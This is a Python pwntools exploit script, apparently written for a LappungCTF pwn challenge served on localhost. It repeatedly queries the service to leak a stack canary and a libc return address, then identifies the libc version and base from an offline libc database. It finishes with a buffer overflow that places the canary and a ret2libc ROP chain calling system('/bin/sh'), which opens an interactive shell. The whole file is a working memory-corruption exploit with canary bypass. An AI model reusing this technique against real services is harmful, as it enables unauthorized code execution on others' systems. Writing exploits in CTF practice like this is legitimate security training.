#!/usr/bin/env python3
from pwn import *
import re

context.update(arch='amd64', os='linux')
context.local_libcdb = "/mnt/c/Users/LENOVO/me/ctf/Event/LappungCTF/Pwn/libc-database/db"
context.log_level = 'debug'
p = remote("localhost", 9999)

def is_junk(value):
    return (value >> 48) == 0xdead

def is_canary(value):
    return (value & 0xff) == 0 and (value >> 48) not in (0, 0xffff, 0xdead)

def gacha_leak():
    p.recvuntil(b'> ')
    seen = set()
    canary = None
    queries = set()
    ret_candidates = {}
    for i in range(1, 3001):
        p.sendline(b'1')
        line = p.recvline(timeout=5)
        match = re.search(rb"0x([0-9a-fA-F]+)", line or b"")
        if not match:
            raise RuntimeError("no match")
        value = int(match.group(1), 16)
        if not is_junk(value):
            seen.add(value)
            if is_canary(value):
                canary = value
                print(f"{canary:#x}")
            elif (value >> 48) == 0 and 0x0000700000000000 <= value < 0x0000800000000000:
                low = value & 0xfff
                if low not in queries:
                    queries.add(low)
                    matches = libcdb.search_by_symbol_offsets({"__libc_start_main_ret": value}, return_raw=True, offline_only=True) or []
                    for raw in matches:
                        libc_id = raw['id']
                        symbols = {name: int(offset, 16) for name, offset in raw.get("symbols", {}).items()}
                        ret_off = symbols.get("__libc_start_main_ret")
                        if ret_off is None or (ret_off & 0xfff) != low:
                            continue
                        base = value - ret_off
                        if base > 0 and (base & 0xfff) == 0:
                            entries = ret_candidates.setdefault(value, [])
                            if not any(entry[0] == libc_id for entry in entries):
                                entries.append((libc_id, base, symbols))

        all_leak = None
        for ret_value, candidates in ret_candidates.items():
            for libc_id, base, symbols in candidates:
                libc_path = (f"/mnt/c/Users/LENOVO/me/ctf/Event/LappungCTF/"f"Pwn/libc-database/libs/{libc_id}/libc.so.6")
                if not os.path.isfile(libc_path):
                    continue

                ret_off = symbols.get("__libc_start_main_ret")
                found = False
                for offset in symbols.values():
                    if offset==ret_off:
                        continue
                    if base+offset in seen:
                        found = True
                        break

                if found:
                    all_leak = (ret_value, libc_id, base, symbols)
                    break
            if all_leak is not None:
                break
        p.recvuntil(b'> ')

        if canary is not None and all_leak is not None:
            ret_value, libc_id, base, symbols, = all_leak
            print(f"Libc: {libc_id}")
            print(f"Libc base: {base:#x}")
            return canary, ret_value, libc_id, base, symbols

try:
    canary, ret_value, libc_id, base, symbols = gacha_leak()
    print(f"Canary: {canary:#x}")
    print(f"Libc: {libc_id}")
    print(f"Libc base: {base:#x}")
    libc_path = (f"/mnt/c/Users/LENOVO/me/ctf/Event/LappungCTF/Pwn/libc-database/libs/{libc_id}/libc.so.6")
    libc = ELF(libc_path, checksec=False)
    libc.address = base
    rop = ROP(libc)
    rop.call(rop.ret)
    rop.system(next(libc.search(b'/bin/sh\0')))
    p.sendline(b'2')
    p.sendline(flat({0x108: canary, 0x118: rop.chain()}))
    # p.sendline(b'yunx1ao.')
    p.interactive()
finally:
    p.close()
